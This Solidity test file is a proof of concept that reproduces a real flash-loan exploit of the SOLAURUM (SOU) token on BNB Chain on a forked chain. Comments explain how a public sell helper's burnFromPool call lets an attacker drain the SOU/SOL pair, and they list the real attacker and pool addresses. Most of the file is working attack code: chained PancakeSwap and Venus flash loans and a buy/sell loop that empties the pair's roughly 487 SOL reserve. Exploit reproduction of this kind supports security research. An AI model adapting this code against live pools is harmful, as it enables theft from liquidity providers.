// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : 486.88 SOL (BEP-20 SOL, the whole SOL reserve of the SOU/SOL pair; attacker kept 455.87 SOL + 47.62 USDT)
// Attacker : https://bscscan.com/address/0xc0c1c58095b3cc11a0181d7cd33e5173871572fc
// Attack Contract : https://bscscan.com/address/0x860a7e9bc059b7109053cac9526340f2919768a8
// Vulnerable Contract : https://bscscan.com/address/0xff1abf9b7302e7f5a56c97e94335f544f5200ae9
// Attack Tx : https://bscscan.com/tx/0x76a23482f33377b58703e5adc3a717f06431758f0a91069047b69145a3ccef54

// @Info
// Vulnerable Contract Code : https://bscscan.com/address/0xff1abf9b7302e7f5a56c97e94335f544f5200ae9#code (SOLAURUM / SOU, contract name TIPToken)
// Sell helper (not verified) : https://bscscan.com/address/0xcb3c6c789f905370cc6ee7d6fca3600239d06fe5
// SOU/SOL pair : https://bscscan.com/address/0x1f4496498bc9d81740233b1a5d55d5bee1516b72
//
// SOU's verified source has the contract name TIPToken, like the TIP token exploited on 2026-10-17
// (src/test/2026-10/TIPMine_exp.sol), and carries [FIX V1] to [FIX V7] notes. It trades on a new pair and still has
//
//     function burnFromPool(uint256 amount) external onlyMining {
//         require(pool != address(0), "Pool not set");
//         require(balanceOf(pool) >= amount, "Pool balance insufficient");
//         _transfer(pool, address(0xdead), amount);
//         _syncPool();
//         emit BurnedFromPool(amount);
//     }
//
// which removes SOU from the pair and syncs it, so the pair is left with the same SOL and less SOU.

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2132856291983040822
//
// The sell helper 0xcb3c6c78... exposes sellTIP(uint256) (selector 0x8a153473) to anyone. In the attack transaction
// each call pulls the caller's SOU, sends 3% to the mining side and 3% to a fee wallet, sells the remaining 94% into
// the pair through the PancakeSwap router with the SOL going to the caller, and then calls SOU.burnFromPool() for
// about 94% of what was just sold. The pair's SOU reserve ends up close to where it was before the sale while the
// SOL paid for that sale is gone, so sells lower the pair's SOL at an almost unchanged SOU reserve.
//
// Attack transaction (all in one transaction):
//   1. Gather 26,000 SOL: flash 600,000 USDT from a PancakeSwap V3 pool, supply it to Venus and borrow 8,000 SOL;
//      flash 8,000 + 5,000 + 3,500 SOL from three PancakeSwap V3 pools; flash-swap 1,500 SOL from a V2 pair.
//   2. Alternate buys of SOU on the pair with sells through the helper (24 buys, 32 sells).
//      The pair's SOL reserve goes from 486.88 SOL to 0.0004 SOL.
//   3. Repay everything in reverse order.
// Result: attacker +455.869510619154324920 SOL and +47.617919208101164266 USDT.
//
// This PoC takes the same real funding legs and then runs its own buy/sell schedule (see _drainPair), computed from
// live balances instead of the attacker's amounts. It ends within 0.1 SOL of the attack. The helper is not verified;
// sellTIP(uint256) is the public signature of its selector. No deal(), vm.prank, vm.store or vm.mock is used.
//
// Run with --evm-version cancun.

interface ISOUERC20 {
    function balanceOf(
        address account
    ) external view returns (uint256);
    function approve(
        address spender,
        uint256 amount
    ) external returns (bool);
    function transfer(
        address to,
        uint256 amount
    ) external returns (bool);
}

interface ISOUV3Pool {
    function flash(
        address recipient,
        uint256 amount0,
        uint256 amount1,
        bytes calldata data
    ) external;
}

interface ISOUV2Pair {
    function swap(
        uint256 amount0Out,
        uint256 amount1Out,
        address to,
        bytes calldata data
    ) external;
}

interface ISOUVToken {
    function mint(
        uint256 mintAmount
    ) external returns (uint256);
    function borrow(
        uint256 borrowAmount
    ) external returns (uint256);
    function repayBorrow(
        uint256 repayAmount
    ) external returns (uint256);
    function redeemUnderlying(
        uint256 redeemAmount
    ) external returns (uint256);
}

interface ISOUComptroller {
    function enterMarkets(
        address[] calldata vTokens
    ) external returns (uint256[] memory);
}

interface ISOUSellHelper {
    function sellTIP(
        uint256 amount
    ) external;
}

interface ISOURouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

contract SOLAURUM_exp is BaseTestWithBalanceLog {
    uint256 blocknumToForkFrom = 139_480_299 - 1;

    ISOUERC20 constant USDT = ISOUERC20(0x55d398326f99059fF775485246999027B3197955);
    ISOUERC20 constant SOL = ISOUERC20(0x570A5D26f7765Ecb712C0924E4De545B89fD43dF);
    ISOUERC20 constant SOU = ISOUERC20(0xFF1abf9B7302E7F5A56C97E94335F544F5200Ae9);
    address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    address constant SOU_SOL_PAIR = 0x1f4496498bc9D81740233B1A5D55d5bEe1516B72;
    ISOUSellHelper constant SELL_HELPER = ISOUSellHelper(0xCB3c6c789f905370cc6ee7D6FCa3600239d06FE5);
    ISOURouter constant ROUTER = ISOURouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);

    // Funding legs of the attack transaction, in the order they are opened.
    ISOUV3Pool constant V3_USDT = ISOUV3Pool(0x92b7807bF19b7DDdf89b706143896d05228f3121); // token0 = USDT
    ISOUV3Pool constant V3_SOL_A = ISOUV3Pool(0xbFFEc96e8f3b5058B1817c14E4380758Fada01EF); // token0 = SOL
    ISOUV3Pool constant V3_SOL_B = ISOUV3Pool(0x9F5a0AD81Fe7fD5dFb84EE7A0CFb83967359BD90); // token1 = SOL
    ISOUV3Pool constant V3_SOL_C = ISOUV3Pool(0x1E4600929Edf7F36B4A7eAc4C7571057D82a246c); // token0 = SOL
    ISOUV2Pair constant V2_SOL = ISOUV2Pair(0x5a98daF16469A07484195Db68b52BcFA23aD09bB); // token0 = SOL
    ISOUVToken constant vUSDT = ISOUVToken(0xfD5840Cd36d94D7229439859C0112a4185BC0255);
    ISOUVToken constant vSOL = ISOUVToken(0xBf515bA4D1b52FFdCeaBF20d31D705Ce789F2cEC);
    ISOUComptroller constant VENUS = ISOUComptroller(0xfD36E2c2a6789Db23113685031d7F16329158384);

    function setUp() public {
        vm.createSelectFork("bsc", blocknumToForkFrom);
        multiAssetLog = true;
        fundingTokens = new address[](2);
        fundingTokens[0] = address(SOL);
        fundingTokens[1] = address(USDT);
        vm.label(address(SOL), "SOL");
        vm.label(address(SOU), "SOU");
        vm.label(address(USDT), "USDT");
        vm.label(SOU_SOL_PAIR, "SOU/SOL pair");
        vm.label(address(SELL_HELPER), "SOU sell helper");
        vm.label(address(ROUTER), "PancakeRouter");
    }

    function testExploit() public balanceLog {
        uint256 solBefore = SOL.balanceOf(address(this));
        uint256 usdtBefore = USDT.balanceOf(address(this));
        uint256 pairSolBefore = SOL.balanceOf(SOU_SOL_PAIR);

        V3_USDT.flash(address(this), 600_000 ether, 0, "");

        emit log_named_decimal_uint("Pair SOL before", pairSolBefore, 18);
        emit log_named_decimal_uint("Pair SOL after", SOL.balanceOf(SOU_SOL_PAIR), 18);
        uint256 solProfit = SOL.balanceOf(address(this)) - solBefore;
        uint256 usdtProfit = USDT.balanceOf(address(this)) - usdtBefore;
        emit log_named_decimal_uint("Attacker SOL profit", solProfit, 18);
        emit log_named_decimal_uint("Attacker USDT profit", usdtProfit, 18);
        // The attack transaction took 455.869510619154324920 SOL and 47.617919208101164266 USDT and left 0.0004 SOL
        // in the pair. This PoC sizes its own trades, so it lands within 0.1 SOL of that.
        assertLt(SOL.balanceOf(SOU_SOL_PAIR), 0.1 ether, "pair not drained");
        assertApproxEqAbs(solProfit, 455_869_510_619_154_324_920, 0.1 ether, "SOL profit differs");
        assertApproxEqAbs(usdtProfit, 47_617_919_208_101_164_266, 0.1 ether, "USDT profit differs");
    }

    // PancakeSwap V3 flash callback: the four V3 legs are told apart by the calling pool.
    function pancakeV3FlashCallback(
        uint256 fee0,
        uint256 fee1,
        bytes calldata
    ) external {
        if (msg.sender == address(V3_USDT)) {
            USDT.approve(address(vUSDT), type(uint256).max);
            require(vUSDT.mint(600_000 ether) == 0, "Venus mint failed");
            address[] memory markets = new address[](1);
            markets[0] = address(vUSDT);
            VENUS.enterMarkets(markets);
            require(vSOL.borrow(8000 ether) == 0, "Venus borrow failed");

            V3_SOL_A.flash(address(this), 8000 ether, 0, "");

            SOL.approve(address(vSOL), type(uint256).max);
            require(vSOL.repayBorrow(8000 ether) == 0, "Venus repay failed");
            require(vUSDT.redeemUnderlying(600_000 ether) == 0, "Venus redeem failed");
            // 2 SOL are sold to cover the 60 USDT flash fee.
            address[] memory path = new address[](3);
            path[0] = address(SOL);
            path[1] = WBNB;
            path[2] = address(USDT);
            SOL.approve(address(ROUTER), type(uint256).max);
            ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
                2 ether, 0, path, address(this), block.timestamp
            );
            USDT.transfer(address(V3_USDT), 600_000 ether + fee0);
        } else if (msg.sender == address(V3_SOL_A)) {
            V3_SOL_B.flash(address(this), 0, 5000 ether, "");
            SOL.transfer(address(V3_SOL_A), 8000 ether + fee0);
        } else if (msg.sender == address(V3_SOL_B)) {
            V3_SOL_C.flash(address(this), 3500 ether, 0, "");
            SOL.transfer(address(V3_SOL_B), 5000 ether + fee1);
        } else if (msg.sender == address(V3_SOL_C)) {
            V2_SOL.swap(1500 ether, 0, address(this), hex"01");
            SOL.transfer(address(V3_SOL_C), 3500 ether + fee0);
        } else {
            revert("unknown pool");
        }
    }

    // PancakeSwap V2 flash-swap callback: all 26,000 SOL are in hand here.
    function pancakeCall(
        address,
        uint256,
        uint256,
        bytes calldata
    ) external {
        require(msg.sender == address(V2_SOL), "only the V2 pair");
        _drainPair();
        // 1,500 SOL plus the 0.25% swap fee.
        SOL.transfer(address(V2_SOL), uint256(1500 ether) * 10_000 / 9975 + 1);
    }

    // Own strategy, not the attacker's amounts. Two facts read from the attack transaction drive it:
    //   - a buy on the pair leaves the buyer about 4% of the SOU that leaves the pair, the rest is burned or taxed,
    //     so a buy shrinks the pair's SOU reserve without touching the SOU the buyer already holds;
    //   - a sellTIP() sells into the pair and then burns about 94% of the sold SOU from the pair, so the SOL paid
    //     out is gone while the pair's SOU reserve barely grows.
    // Selling a little and buying back with the SOL just received therefore keeps the SOL where it was, costs few
    // SOU, and cuts the pair's SOU reserve by about 15% each round. After 60 rounds the SOU in hand is thousands
    // of times the pair's reserve, and selling it takes the pair's SOL.
    function _drainPair() internal {
        SOL.approve(address(ROUTER), type(uint256).max);
        SOU.approve(address(SELL_HELPER), type(uint256).max);

        _buy(SOL.balanceOf(address(this)));

        for (uint256 i = 0; i < 60; i++) {
            uint256 solBefore = SOL.balanceOf(address(this));
            SELL_HELPER.sellTIP(SOU.balanceOf(SOU_SOL_PAIR) / 5);
            _buy(SOL.balanceOf(address(this)) - solBefore);
        }

        // Sell what is left, half of it at a time.
        for (uint256 i = 0; i < 8; i++) {
            uint256 left = SOU.balanceOf(address(this));
            SELL_HELPER.sellTIP(i == 7 ? left : left / 2);
        }
    }

    function _buy(
        uint256 solIn
    ) internal {
        address[] memory path = new address[](2);
        path[0] = address(SOL);
        path[1] = address(SOU);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(solIn, 0, path, address(this), block.timestamp);
    }
}
